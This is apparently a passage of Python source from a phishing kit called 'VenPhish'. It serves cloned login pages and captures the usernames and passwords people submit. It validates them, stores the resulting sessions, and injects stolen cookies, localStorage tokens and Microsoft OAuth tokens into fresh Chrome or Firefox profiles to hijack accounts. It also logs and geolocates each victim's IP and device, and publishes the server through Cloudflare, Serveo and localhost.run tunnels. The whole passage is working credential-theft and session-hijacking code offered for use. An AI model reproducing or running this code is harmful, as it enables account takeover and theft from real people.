        _sessions = json.loads(SESSIONS_FILE.read_text())
        _session_cnt = len(_sessions)
    except Exception:
        _sessions = {}


def find_firefox():
    for path in filter(None, [
        _which("firefox"),
        _which("firefox-esr"),
        "/usr/bin/firefox",
        "/snap/bin/firefox",
        os.path.join(TERMUX_PREFIX, "bin", "firefox") if IS_TERMUX else None,
        "/Applications/Firefox.app/Contents/MacOS/firefox",
        r"C:\Program Files\Mozilla Firefox\firefox.exe",
        r"C:\Program Files (x86)\Mozilla Firefox\firefox.exe",
        str(BUNDLE_DIR / "firefox" / f"firefox{EXE}"),
    ]):
        if os.path.exists(path):
            return path
    return None


def find_chrome(allow_bundled=True):
    for path in filter(None, [
        _which("google-chrome"),
        _which("google-chrome-stable"),
        _which("chromium"),
        _which("chromium-browser"),
        _which("brave-browser"),
        _which("microsoft-edge"),
        _which("chrome"),
        "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
        "/Applications/Chromium.app/Contents/MacOS/Chromium",
        "/Applications/Brave Browser.app/Contents/MacOS/Brave Browser",
        "/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge",
        r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe",
        r"C:\Program Files\Microsoft\Edge\Application\msedge.exe",
        r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
        r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe",
    ]):
        if os.path.exists(path):
            return path
    if allow_bundled:
        return _bundled_chrome_binary()
    return None


class WSClient:
    def __init__(self, url):
        from urllib.parse import urlparse
        u = urlparse(url)
        self.host = u.hostname
        self.port = u.port or (443 if u.scheme == "wss" else 80)
        self.path = u.path or "/"
        if u.query: self.path += "?" + u.query
        self.sock = socket.create_connection((self.host, self.port), timeout=10)

    def handshake(self):
        key = base64.b64encode(os.urandom(16)).decode()
        req = (
            f"GET {self.path} HTTP/1.1\r\n"
            f"Host: {self.host}:{self.port}\r\n"
            f"Upgrade: websocket\r\n"
            f"Connection: Upgrade\r\n"
            f"Sec-WebSocket-Key: {key}\r\n"
            f"Sec-WebSocket-Version: 13\r\n\r\n"
        )
        self.sock.sendall(req.encode())
        resp = b""
        while b"\r\n\r\n" not in resp:
            chunk = self.sock.recv(4096)
            if not chunk: return False
            resp += chunk
        return b"101" in resp.split(b"\r\n", 1)[0]

    def send_text(self, text):
        data = text.encode("utf-8")
        length = len(data)
        mask = os.urandom(4)
        frame = bytes([0x81])
        if length < 126:
            frame += bytes([0x80 | length])
        elif length < 65536:
            frame += bytes([0xfe]) + struct.pack(">H", length)
        else:
            frame += bytes([0xff]) + struct.pack(">Q", length)
        frame += mask
        frame += bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        self.sock.sendall(frame)

    def recv_text(self, timeout=5):
        self.sock.settimeout(timeout)
        try:
            hdr = self._recvn(2)
            if not hdr: return None
            length = hdr[1] & 0x7f
            if length == 126:
                length = struct.unpack(">H", self._recvn(2))[0]
            elif length == 127:
                length = struct.unpack(">Q", self._recvn(8))[0]
            data = self._recvn(length)
            return data.decode("utf-8", errors="replace") if data else None
        except socket.timeout:
            return None

    def _recvn(self, n):
        buf = b""
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk: return None
            buf += chunk
        return buf

    def close(self):
        try: self.sock.close()
        except Exception: pass


def _free_port():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


def inject_chrome(session, custom_url=None):
    chrome = find_chrome()
    if not chrome:
        return False, "no Chrome/Chromium/Edge/Brave found"

    profile = Path(tempfile.mkdtemp(prefix="venphish-chrome-"))
    port    = _free_port()

    kind = session["kind"]
    url  = custom_url or session["url"]

    args = [
        chrome,
        f"--user-data-dir={profile}",
        f"--remote-debugging-port={port}",
        "--no-first-run", "--no-default-browser-check",
        "--disable-popup-blocking", "--disable-features=InfiniteSessionRestore",
        "--mute-audio",
        "--disable-dev-shm-usage",
    ]
    needs_nosandbox = (
        str(chrome).startswith(str(BUNDLE_DIR))
        or (hasattr(os, "geteuid") and os.geteuid() == 0)
    )
    if needs_nosandbox:
        args.append("--no-sandbox")
    args.append("about:blank")

    def _spawn(argv):
        return subprocess.Popen(
            argv,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True,
        )

    try:
        proc = _spawn(args)
    except Exception as e:
        shutil.rmtree(profile, ignore_errors=True)
        return False, f"launch failed: {e}"

    if not needs_nosandbox:
        time.sleep(1.0)
        if proc.poll() is not None:
            args.insert(-1, "--no-sandbox")
            try:
                proc = _spawn(args)
            except Exception as e:
                shutil.rmtree(profile, ignore_errors=True)
                return False, f"launch failed: {e}"

    def _abandon(msg):
        kill_tree(proc)
        time.sleep(0.5)
        shutil.rmtree(profile, ignore_errors=True)
        return False, msg

    ws_url = None
    for _ in range(60):
        time.sleep(0.3)
        try:
            r = urllib.request.urlopen(f"http://127.0.0.1:{port}/json/version", timeout=1)
            ws_url = json.loads(r.read())["webSocketDebuggerUrl"]
            break
        except Exception:
            continue
    if not ws_url:
        return _abandon("Chrome CDP never came up")

    try:
        r = urllib.request.urlopen(f"http://127.0.0.1:{port}/json", timeout=5)
        targets = json.loads(r.read())
        page = next((t for t in targets if t.get("type") == "page"), None)
        if not page:
            return _abandon("no page target")
        page_ws = page["webSocketDebuggerUrl"]
    except Exception as e:
        return _abandon(f"CDP /json failed: {e}")

    try:
        ws = WSClient(page_ws)
        if not ws.handshake():
            return _abandon("WebSocket handshake failed")
    except Exception as e:
        return _abandon(f"WS connect failed: {type(e).__name__}: {e}")

    msg_id = [0]
    def send(method, params=None):
        msg_id[0] += 1
        ws.send_text(json.dumps({"id": msg_id[0], "method": method, "params": params or {}}))
        return ws.recv_text(timeout=5)

    try:
        send("Network.enable")
        send("Page.enable")
    except Exception as e:
        try: ws.close()
        except Exception: pass
        return _abandon(f"CDP setup failed: {type(e).__name__}: {e}")

    try:
        if kind == "cookies":
            for c in session["data"]:
                send("Network.setCookie", {
                    "name":     c.get("name", ""),
                    "value":    c.get("value", ""),
                    "domain":   c.get("domain", ""),
                    "path":     c.get("path", "/"),
                    "secure":   c.get("secure", True),
                    "httpOnly": c.get("httpOnly", False),
                    "sameSite": "Lax",
                })
            send("Page.navigate", {"url": url})

        elif kind == "token":
            parsed = urllib.parse.urlparse(url)
            origin = f"{parsed.scheme}://{parsed.netloc}"
            send("Page.navigate", {"url": origin + "/login"})
            time.sleep(2.5)
            token = session["data"]["token"]
            key   = session["data"].get("localstorage_key", "token")
            send("Runtime.evaluate", {
                "expression": (
                    f"(function(){{"
                    f"localStorage.setItem({json.dumps(key)}, {json.dumps(token)});"
                    f"location.href = {json.dumps(url)};"
                    f"}})();"
                ),
                "awaitPromise": False,
            })

        elif kind == "oauth":
            send("Page.navigate", {"url": url})
    except Exception as e:
        try: ws.close()
        except Exception: pass
        return _abandon(f"session injection failed: {type(e).__name__}: {e}")

    try: ws.close()
    except Exception: pass
    return True, f"Chrome launched → {url}"


FIREFOX_PREFS = """\
user_pref("browser.startup.homepage_override.mstone", "ignore");
user_pref("browser.rights.3.shown", true);
user_pref("app.update.auto", false);
user_pref("app.update.enabled", false);
user_pref("datareporting.policy.firstRunURL", "");
user_pref("datareporting.healthreport.service.enabled", false);
user_pref("datareporting.policy.dataSubmissionEnabled", false);
user_pref("browser.shell.checkDefaultBrowser", false);
user_pref("toolkit.telemetry.enabled", false);
user_pref("browser.startup.homepage", "about:blank");
user_pref("startup.homepage_welcome_url", "");
user_pref("browser.aboutwelcome.enabled", false);
user_pref("trailhead.firstrun.didSeeAboutWelcome", true);
user_pref("browser.disableResetPrompt", true);
user_pref("browser.sessionstore.resume_from_crash", false);
"""


FF_COOKIE_SCHEMA = (
    "CREATE TABLE moz_cookies (id INTEGER PRIMARY KEY, originAttributes TEXT NOT NULL "
    "DEFAULT '', name TEXT, value TEXT, host TEXT, path TEXT, expiry INTEGER, "
    "lastAccessed INTEGER, creationTime INTEGER, isSecure INTEGER, isHttpOnly INTEGER, "
    "inBrowserElement INTEGER DEFAULT 0, sameSite INTEGER DEFAULT 0, "
    "schemeMap INTEGER DEFAULT 0, isPartitionedAttributeSet INTEGER DEFAULT 0, "
    "updateTime INTEGER, CONSTRAINT moz_uniqueid UNIQUE (name, host, path, originAttributes))"
)
FF_COOKIE_VERSION = 17


def _firefox_cookie_schema():
    try:
        roots = [Path.home() / ".mozilla" / "firefox",
                 Path.home() / "snap/firefox/common/.mozilla/firefox",
                 Path.home() / "Library/Application Support/Firefox/Profiles",
                 Path(os.environ.get("APPDATA", "")) / "Mozilla/Firefox/Profiles"]
        for root in roots:
            if not root.is_dir():
                continue
            for db in root.glob("*/cookies.sqlite"):
                try:
                    con = sqlite3.connect(f"file:{db}?immutable=1", uri=True)
                    ver = con.execute("PRAGMA user_version").fetchone()[0]
                    row = con.execute(
                        "SELECT sql FROM sqlite_master WHERE name='moz_cookies'").fetchone()
                    con.close()
                    if row and row[0] and int(ver) > 0:
                        return row[0], int(ver)
                except Exception:
                    continue
    except Exception:
        pass
    return FF_COOKIE_SCHEMA, FF_COOKIE_VERSION


def inject_firefox(session, custom_url=None):
    firefox = find_firefox()
    if not firefox:
        return False, "Firefox not found. Install Firefox or use Chrome."

    profile = Path(tempfile.mkdtemp(prefix="venphish-ff-"))

    def _abandon(msg):
        shutil.rmtree(profile, ignore_errors=True)
        return False, msg

    (profile / "user.js").write_text(FIREFOX_PREFS)
    (profile / "prefs.js").write_text(FIREFOX_PREFS)

    kind = session.get("kind", "")
    data = session.get("data")
    url  = custom_url or session.get("url", "")
    if not url:
        return _abandon("session has no URL recorded")

    if kind == "cookies":
        try:
            db = profile / "cookies.sqlite"
            create_sql, user_ver = _firefox_cookie_schema()
            conn = sqlite3.connect(str(db))
            conn.execute(create_sql)
            conn.execute(f"PRAGMA user_version = {int(user_ver)}")

            cols = {r[1] for r in conn.execute("PRAGMA table_info(moz_cookies)")}
            now_us = int(time.time() * 1_000_000)
            exp    = int(time.time()) + 30 * 86400
            for c in (data or []):
                dom  = c.get("domain", "")
                host = cookie_host(dom)
                row = {
                    "name": c.get("name", ""), "value": c.get("value", ""),
                    "host": host, "path": c.get("path", "/"),
                    "expiry": c.get("expires") or exp,
                    "lastAccessed": now_us, "creationTime": now_us,
                    "isSecure": 1 if c.get("secure") else 0,
                    "isHttpOnly": 1 if c.get("httpOnly") else 0,
                    "sameSite": 0, "schemeMap": 3, "updateTime": now_us,
                }
                row = {k: v for k, v in row.items() if k in cols}
                try:
                    conn.execute(
                        f"INSERT INTO moz_cookies ({','.join(row)}) "
                        f"VALUES ({','.join('?' * len(row))})",
                        tuple(row.values()))
                except sqlite3.IntegrityError:
                    pass
            conn.commit(); conn.close()
        except Exception as e:
            return _abandon(f"cookie write failed: {e}")

    elif kind == "token":
        data  = data or {}
        key   = data.get("localstorage_key", "token")
        value = json.dumps(data.get("token"))
        bootstrap = profile / "bootstrap.html"
        parsed = urllib.parse.urlparse(url)
        origin = f"{parsed.scheme}://{parsed.netloc}"
        bootstrap.write_text(f"""<!DOCTYPE html>
<html><body><script>
(function(){{
    var w = window.open('{origin}/', '_blank');
    setTimeout(function(){{
        try {{
            w.localStorage.setItem({json.dumps(key)}, {value});
            w.location.href = {json.dumps(url)};
        }} catch(e){{ document.body.innerHTML = 'Open DevTools on {origin} and run:<br><pre>localStorage.setItem('+{json.dumps(key)}+', '+{json.dumps(value)}+');location.reload();</pre>'; }}
        window.close();
    }}, 1500);
}})();
</script>
<p>Opening target with session token...</p>
</body></html>""")
        url = bootstrap.as_uri()

    elif kind == "oauth":
        token = (data or {}).get("access_token", "")
        bootstrap = profile / "bootstrap.html"
        bootstrap.write_text(f"""<!DOCTYPE html>
<html><head><title>Microsoft OAuth Session</title></head>
<body style="font-family:sans-serif;max-width:720px;margin:40px auto;line-height:1.5;">
<h2>Microsoft OAuth tokens captured</h2>
<p>Browser auto-login via ROPC tokens requires an extra flow. Use the tokens below with API tools:</p>
<pre style="background:#f4f4f4;padding:12px;overflow:auto;word-break:break-all;">curl -H "Authorization: Bearer {token[:80]}..." https://graph.microsoft.com/v1.0/me</pre>
<p>Full tokens saved to <code>sessions.json</code>. Opening Office portal. Paste token manually if prompted.</p>
<script>setTimeout(function(){{location.href='{url}';}},4000);</script>
</body></html>""")
        url = bootstrap.as_uri()

    env = os.environ.copy()
    env["MOZ_NO_REMOTE"] = "1"
    env.pop("MOZ_PROFILE_MIGRATION", None)
    try:
        subprocess.Popen(
            [firefox, "--profile", str(profile), "--no-remote", "--new-window", url],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True, env=env,
        )
        return True, f"Firefox launched → {url}"
    except Exception as e:
        return _abandon(f"launch failed: {e}")


MIME = {
    ".html":  "text/html; charset=utf-8",
    ".css":   "text/css; charset=utf-8",
    ".js":    "application/javascript; charset=utf-8",
    ".png":   "image/png", ".jpg": "image/jpeg", ".jpeg": "image/jpeg",
    ".svg":   "image/svg+xml; charset=utf-8",
    ".ico":   "image/x-icon",
    ".woff2": "font/woff2", ".woff": "font/woff",
    ".json":  "application/json",
    ".webp":  "image/webp",
    ".gif":   "image/gif",
}

def parse_ua(ua):
    if not ua: return "unknown"
    ual = ua.lower()
    os_name = "?"
    for pat, name in [
        ("windows nt 11", "Windows 11"), ("windows nt 10", "Windows 10"),
        ("windows", "Windows"), ("iphone", "iOS"), ("ipad", "iPadOS"),
        ("android", "Android"), ("mac os x", "macOS"), ("linux", "Linux"),
        ("cros", "ChromeOS"),
    ]:
        if pat in ual: os_name = name; break
    br = "?"
    for pat, name in [("edg/", "Edge"), ("opr/", "Opera"), ("firefox/", "Firefox"),
                      ("chrome/", "Chrome"), ("safari/", "Safari")]:
        if pat in ual:
            m = re.search(pat + r"(\d+)", ual)
            br = f"{name} {m.group(1)}" if m else name
            break
    if os_name == "?" and br == "?":
        return "unknown"
    return f"{os_name} {G_DOT} {br}"


_PRIVATE_PREFIXES = ("127.", "10.", "192.168.", "172.16.", "172.17.", "172.18.",
                     "172.19.", "172.20.", "172.21.", "172.22.", "172.23.",
                     "172.24.", "172.25.", "172.26.", "172.27.", "172.28.",
                     "172.29.", "172.30.", "172.31.", "::1", "fc", "fd")


def _is_local(addr):
    a = (addr or "").lower()
    return any(a.startswith(p) for p in _PRIVATE_PREFIXES)


def client_ip(handler):
    peer = handler.client_address[0] if handler.client_address else ""
    if not _is_local(peer):
        return peer
    for header in ("CF-Connecting-IP", "True-Client-IP", "X-Real-IP"):
        val = handler.headers.get(header, "").strip()
        if val:
            return val
    fwd = handler.headers.get("X-Forwarded-For", "")
    if fwd:
        first = fwd.split(",")[0].strip()
        if first:
            return first
    return peer


def geo_lookup(ip):
    if not GEO_LOOKUP or not ip or _is_local(ip):
        return {}
    try:
        req = urllib.request.Request(
            f"http://ip-api.com/json/{urllib.parse.quote(ip)}"
            "?fields=status,country,countryCode,regionName,city,isp,org,as,proxy,hosting",
            headers={"User-Agent": f"VenPhish/{VERSION}"})
        with urllib.request.urlopen(req, timeout=4) as r:
            d = json.loads(r.read().decode("utf-8", "replace"))
        if d.get("status") != "success":
            return {}
        return {
            "country": d.get("country", ""), "country_code": d.get("countryCode", ""),
            "region":  d.get("regionName", ""), "city": d.get("city", ""),
            "isp":     d.get("isp", ""), "org": d.get("org", ""), "asn": d.get("as", ""),
            "proxy":   bool(d.get("proxy")), "hosting": bool(d.get("hosting")),
        }
    except Exception:
        return {}


def _write_visits():
    with _lock:
        snapshot = json.dumps(_visits[-2000:], indent=2)
    try:
        tmp = VISITS_FILE.with_suffix(".json.tmp")
        tmp.write_text(snapshot, encoding="utf-8")
        tmp.replace(VISITS_FILE)
    except Exception:
        pass


def _log_visit_line(v):
    try:
        if VISITS_LOG.exists() and VISITS_LOG.stat().st_size > LOG_MAX_BYTES:
            VISITS_LOG.replace(VISITS_LOG.with_suffix(".log.1"))
    except Exception:
        pass
    try:
        with open(VISITS_LOG, "a", encoding="utf-8") as f:
            f.write("─" * 76 + "\n")
            f.write(f"VISIT #{v['n']:04d}  |  {v['time']}\n")
            f.write(f"IP        : {v['ip']}\n")
            f.write(f"Device    : {v['device']}\n")
            f.write(f"UA        : {v['ua']}\n")
            f.write(f"Template  : {v['template']}\n")
            f.write(f"Path      : {v['path']}\n")
            if v.get("referer"):  f.write(f"Referer   : {v['referer']}\n")
            if v.get("language"): f.write(f"Language  : {v['language']}\n")
            g = v.get("geo") or {}
            if g:
                loc = ", ".join(x for x in (g.get("city"), g.get("region"), g.get("country")) if x)
                if loc: f.write(f"Location  : {loc}\n")
                if g.get("isp"): f.write(f"ISP       : {g['isp']}\n")
                if g.get("asn"): f.write(f"ASN       : {g['asn']}\n")
                flags = [k for k in ("proxy", "hosting") if g.get(k)]
                if flags: f.write(f"Flags     : {', '.join(flags)}\n")
            f.write("\n")
    except Exception:
        pass


def print_visit(v):
    w   = ui_width()
    g   = v.get("geo") or {}
    loc = ", ".join(x for x in (g.get("city"), g.get("region"), g.get("country")) if x)
    flags = ""
    if g.get("proxy"):   flags += f"  {NEON_AMBER}[proxy]{RST}"
    if g.get("hosting"): flags += f"  {NEON_AMBER}[hosting]{RST}"

    head = f" {G_DIAMOND} VISIT #{v['n']:04d} "
    tail = f" {v['time'][11:19]} UTC "
    fill = max(0, w - vis_len(head) - vis_len(tail) - 1)
    print()
    print(f"  {DEEP_RED}{G_TL}{G_H}{RST}{NEON_CYN}{BLD}{head}{RST}"
          f"{DEEP_RED}{G_H * fill}{RST}{DIM_GRY}{tail}{RST}{DEEP_RED}{G_TR}{RST}")
    print(_row("ip", f"{v['ip']}{flags}", NEON_YEL + BLD, w))
    print(_row("device", v["device"], NEON_CYN, w))
    if loc:
        print(_row("location", loc, NEON_PUR, w))
    if g.get("isp"):
        print(_row("isp", g["isp"], DIM_WHT, w))
    if g.get("asn"):
        print(_row("asn", g["asn"], DIM_GRY, w))
    if v.get("referer"):
        print(_row("referer", v["referer"], NEON_BLU, w))
    if v.get("language"):
        print(_row("lang", v["language"], DIM_GRY, w))
    print(panel_bottom(w))
    print()


def record_visit(template, ip, ua, path, referer, language):
    global _visit_cnt
    now = time.monotonic()
    key = (ip, ua)
    with _lock:
        last = _visit_seen.get(key)
        if last is not None and now - last < VISIT_DEDUPE:
            _visit_seen[key] = now
            return
        _visit_seen[key] = now
        if len(_visit_seen) > 4096:
            for k in [k for k, t in _visit_seen.items() if now - t > VISIT_DEDUPE]:
                _visit_seen.pop(k, None)
        _visit_cnt += 1
        v = {
            "n": _visit_cnt,
            "time": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"),
            "ip": ip, "ua": ua, "device": parse_ua(ua),
            "template": template, "path": path,
            "referer": referer, "language": language, "geo": {},
        }
        _visits.append(v)

    def _enrich():
        g = geo_lookup(ip)
        if g:
            with _lock:
                v["geo"] = g
        print_visit(v)
        _log_visit_line(v)
        _write_visits()
        write_stats()

    threading.Thread(target=_enrich, daemon=True).start()


def load_visits():
    global _visits, _visit_cnt
    if not VISITS_FILE.exists():
        return
    try:
        data = json.loads(VISITS_FILE.read_text())
        if isinstance(data, list):
            _visits = data
            _visit_cnt = max((int(x.get("n", 0)) for x in data), default=0)
    except Exception:
        pass


class Handler(http.server.BaseHTTPRequestHandler):
    template_dir  = None
    template_key  = ""
    redirect_url  = "https://www.google.com"
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args): pass

    def _common_headers(self, length, ct):
        self.send_header("Content-Type", ct)
        self.send_header("Content-Length", str(length))
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Connection", "close")

    def _reply(self, code, payload, ct):
        try:
            self.send_response(code)
            self._common_headers(len(payload), ct)
            self.end_headers()
            self.wfile.write(payload)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError, TimeoutError, OSError):
            self.close_connection = True

    def _fail(self, code):
        try:
            self.send_error(code)
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError, TimeoutError, OSError):
            self.close_connection = True

    def _read_body(self, limit=16384):
        te = self.headers.get("Transfer-Encoding", "").lower()
        if "chunked" in te:
            buf = bytearray()
            while True:
                line = self.rfile.readline(64)
                if not line:
                    return None
                size_part = line.strip().split(b";", 1)[0]
                try:
                    size = int(size_part, 16)
                except ValueError:
                    return None
                if size == 0:
                    while True:
                        trailer = self.rfile.readline(1024)
                        if not trailer or trailer in (b"\r\n", b"\n"):
                            break
                    return bytes(buf)
                if len(buf) + size > limit:
                    return None
                chunk = self.rfile.read(size)
                if len(chunk) != size:
                    return None
                buf += chunk
                self.rfile.read(2)
        try:
            length = int(self.headers.get("Content-Length", 0))
        except ValueError:
            return None
        if length <= 0 or length > limit:
            return None
        body = self.rfile.read(length)
        return body if len(body) == length else None

    def do_GET(self):
        if self.path == _HEALTH_PATH:
            self._reply(200, _RUN_TOKEN.encode(), "text/plain")
        elif self.path == "/stats":
            self._serve_stats()
        else:
            self._serve_file()

    def do_HEAD(self):
        path = urllib.parse.unquote(self.path.split("?", 1)[0]).lstrip("/") or "index.html"
        if self.path == "/stats":
            self._reply_head(200, "application/json"); return
        target = self._resolve(path)
        if target is None:
            self._fail(404); return
        try:
            size = target.stat().st_size
        except OSError:
            self._fail(500); return
        self._reply_head(200, MIME.get(target.suffix.lower(), "application/octet-stream"), size)

    def _reply_head(self, code, ct, length=0):
        try:
            self.send_response(code)
            self._common_headers(length, ct)
            self.end_headers()
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError, TimeoutError, OSError):
            self.close_connection = True

    def do_POST(self):
        if self.path == "/capture":
            self._handle_capture()
        else:
            self._fail(405)

    def _serve_stats(self):
        with _lock:
            payload = {
                "captures": _cap_count, "valid": _valid_cnt,
                "invalid":  _invalid_cnt, "sessions": _session_cnt,
                "visits":   _visit_cnt,
                "template": self.template_key,
            }
        resp = json.dumps(payload).encode()
        self._reply(200, resp, "application/json")

    def _handle_capture(self):
        global _cap_count, _valid_cnt, _invalid_cnt

        ct = self.headers.get("Content-Type", "")
        if not ct.startswith("application/json"):
            self._fail(415); return
        try:
            body = self._read_body()
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError, TimeoutError, OSError):
            self.close_connection = True; return
        if body is None:
            self._fail(400); return
        try:
            data = json.loads(body)
        except Exception:
            self._fail(400); return
        if not isinstance(data, dict):
            self._fail(400); return

        username = str(data.get("username", "")).strip()[:256]
        password = str(data.get("password", "")).strip()[:512]
        ip = client_ip(self)
        ua = self.headers.get("User-Agent", "")

        if not (username or password):
            resp = json.dumps({"status": "ok", "redirect": self.redirect_url}).encode()
            self._reply(200, resp, "application/json"); return

        try:
            status, note, session = authenticate(self.template_key, username, password)
        except Exception as e:
            status, note, session = "unverified", f"validator error: {type(e).__name__}", None

        with _lock:
            _cap_count += 1
            n = _cap_count
            if status == "valid":   _valid_cnt += 1
            if status == "invalid": _invalid_cnt += 1

        session_saved = False
        if session:
            try:
                session_saved = save_session(n, self.template_key, session)
            except Exception:
                session_saved = False
            if session_saved and AUTO_INJECT != "never":
                try:
                    _inject_q.put_nowait(n)
                except Exception:
                    pass

        try:
            print_capture(self.template_key, ip, ua, username, password, n, status, note, session_saved)
            log_capture(self.template_key, ip, ua, username, password, n, status, note, session)
            write_stats()
        except Exception:
            pass

        resp = json.dumps({
            "status":   status,
            "redirect": self.redirect_url if status != "invalid" else "",
        }).encode()
        self._reply(200, resp, "application/json")

    def _resolve(self, path):
        if self.template_dir is None:
            return None
        try:
            root = self.template_dir.resolve()
            target = (root / path).resolve()
            target.relative_to(root)
        except (ValueError, OSError):
            return None
        return target if target.is_file() else None

    def _serve_file(self):
        path = urllib.parse.unquote(self.path.split("?", 1)[0]).lstrip("/")
        if not path: path = "index.html"
        target = self._resolve(path)
        if target is None:
            self._fail(404); return
        try:
            content = target.read_bytes()
        except OSError:
            self._fail(500); return

        if target.suffix.lower() in (".html", ".htm"):
            try:
                record_visit(
                    self.template_key,
                    client_ip(self),
                    self.headers.get("User-Agent", ""),
                    self.path,
                    self.headers.get("Referer", ""),
                    self.headers.get("Accept-Language", ""),
                )
            except Exception:
                pass

        ct = MIME.get(target.suffix.lower(), "application/octet-stream")
        self._reply(200, content, ct)


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads      = True

    def handle_error(self, request, client_address):
        exc = sys.exc_info()[1]
        if isinstance(exc, (BrokenPipeError, ConnectionResetError,
                            ConnectionAbortedError, TimeoutError, socket.timeout)):
            return
        traceback.print_exc()


def lan_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("10.255.255.255", 65530))
        addr = s.getsockname()[0]; s.close(); return addr
    except Exception:
        return "127.0.0.1"


def _tunnel_log_path(name):
    return BASE_DIR / f".{name}.log"


def _kill_tunnel(proc, log_f=None):
    if proc is not None:
        try:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
                proc.wait(timeout=3)
        except Exception:
            try: proc.kill()
            except Exception: pass
        for stream in (proc.stdout, proc.stderr):
            try:
                if stream: stream.close()
            except Exception:
                pass
    if log_f is not None:
        try: log_f.close()
        except Exception: pass


def _spawn_drainer(proc, regex, result, event):
    log_f = result["log"]

    def _pump(stream):
        try:
            while True:
                line = stream.readline()
                if not line:
                    break
                try:
                    log_f.write(line)
                    log_f.flush()
                except Exception:
                    pass
                if result.get("url") is None:
                    txt = line.decode("utf-8", errors="replace")
                    m = regex.search(txt)
                    if m:
                        result["url"] = m.group(0)
                        event.set()
                    elif "ingress" in txt.lower() and "http_status:404" in txt:
                        result["warn_config"] = True
        except Exception:
            pass

    for stream in (proc.stdout, proc.stderr):
        t = threading.Thread(target=_pump, args=(stream,), daemon=True)
        t.start()


def start_tunnel_cloudflared(port):
    cf = ensure_cloudflared()
    if not cf: return None, None, "cloudflared unavailable"
    info("Starting Cloudflare tunnel...")

    cf_home = BASE_DIR / ".cloudflared-home"
    cf_home.mkdir(exist_ok=True)
    env = os.environ.copy()
    env["HOME"]            = str(cf_home)
    env["USERPROFILE"]     = str(cf_home)
    for var in ("TUNNEL_ORIGIN_CERT", "TUNNEL_CONFIG", "TUNNEL_CRED_FILE",
                "TUNNEL_ID", "TUNNEL_TOKEN", "CLOUDFLARED_OPTS"):
        env.pop(var, None)

    try:
        proc = subprocess.Popen(
            [cf, "tunnel", "--no-autoupdate",
             "--config", os.devnull,
             "--protocol", "http2",
             "--edge-ip-version", "4",
             "--loglevel", "info",
             "--url", f"http://127.0.0.1:{port}"],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.DEVNULL,
            env=env,
        )
    except Exception as e:
        return None, None, str(e)

    log_f = open(_tunnel_log_path("cloudflared"), "ab")
    result = {"url": None, "log": log_f}
    event  = threading.Event()
    rx     = re.compile(r"https://[a-z0-9][a-z0-9-]*\.trycloudflare\.com", re.IGNORECASE)
    _spawn_drainer(proc, rx, result, event)

    event.wait(timeout=60)

    if result.get("warn_config"):
        warn("cloudflared loaded a pre-existing config, tunnel may 404")

    if result["url"]:
        time.sleep(5)
        return result["url"], proc, "cloudflared"

    if proc.poll() is not None:
        _kill_tunnel(proc, log_f)
        return None, None, f"cloudflared exited early (code {proc.returncode})"
    _kill_tunnel(proc, log_f)
    return None, None, "no URL captured"


def start_tunnel_serveo(port):
    if not shutil.which("ssh"): return None, None, "ssh not installed"
    info("Starting Serveo tunnel...")
    try:
        proc = subprocess.Popen(
            ["ssh", "-o", "StrictHostKeyChecking=no",
             "-o", "ServerAliveInterval=30",
             "-o", "ExitOnForwardFailure=yes",
             "-o", "BatchMode=yes",
             "-o", "ConnectTimeout=10",
             "-o", "NumberOfPasswordPrompts=0",
             "-R", f"80:localhost:{port}", "serveo.net"],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.DEVNULL,
        )
    except Exception as e:
        return None, None, str(e)

    log_f = open(_tunnel_log_path("serveo"), "ab")
    result = {"url": None, "log": log_f}
    event  = threading.Event()
    rx     = re.compile(
        r"https?://(?!console\.|www\.)[a-z0-9-]+\.serveo\.net", re.IGNORECASE)
    _spawn_drainer(proc, rx, result, event)

    deadline = time.time() + 30
    while time.time() < deadline and not event.is_set():
        if proc.poll() is not None:
            break
        event.wait(timeout=0.5)

    if not result["url"] and proc.poll() is not None:
        _kill_tunnel(proc, log_f)
        return None, None, "serveo refused the connection (needs an SSH key)"

    if result["url"]:
        time.sleep(2)
        return result["url"], proc, "serveo"

    _kill_tunnel(proc, log_f)
    return None, None, "no URL captured"

def start_tunnel_localhost_run(port):
    if not shutil.which("ssh"): return None, None, "ssh not installed"
    info("Starting localhost.run tunnel...")
    try:
        proc = subprocess.Popen(
            ["ssh", "-o", "StrictHostKeyChecking=no",
             "-o", "ServerAliveInterval=30",
             "-o", "ExitOnForwardFailure=yes",
             "-R", f"80:localhost:{port}", "nokey@localhost.run"],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.DEVNULL,
        )
    except Exception as e:
        return None, None, str(e)

    log_f = open(_tunnel_log_path("localhost_run"), "ab")
    result = {"url": None, "log": log_f}
    event  = threading.Event()
    rx     = re.compile(r"https://[a-z0-9][a-z0-9-]*\.lhr\.\w+", re.IGNORECASE)
    _spawn_drainer(proc, rx, result, event)

    event.wait(timeout=30)

    if result["url"]:
        time.sleep(2)
        return result["url"], proc, "localhost.run"

    _kill_tunnel(proc, log_f)
    return None, None, "no URL captured"


def verify_tunnel(url, retries=10, delay=3):
    probe = url.rstrip("/") + _HEALTH_PATH
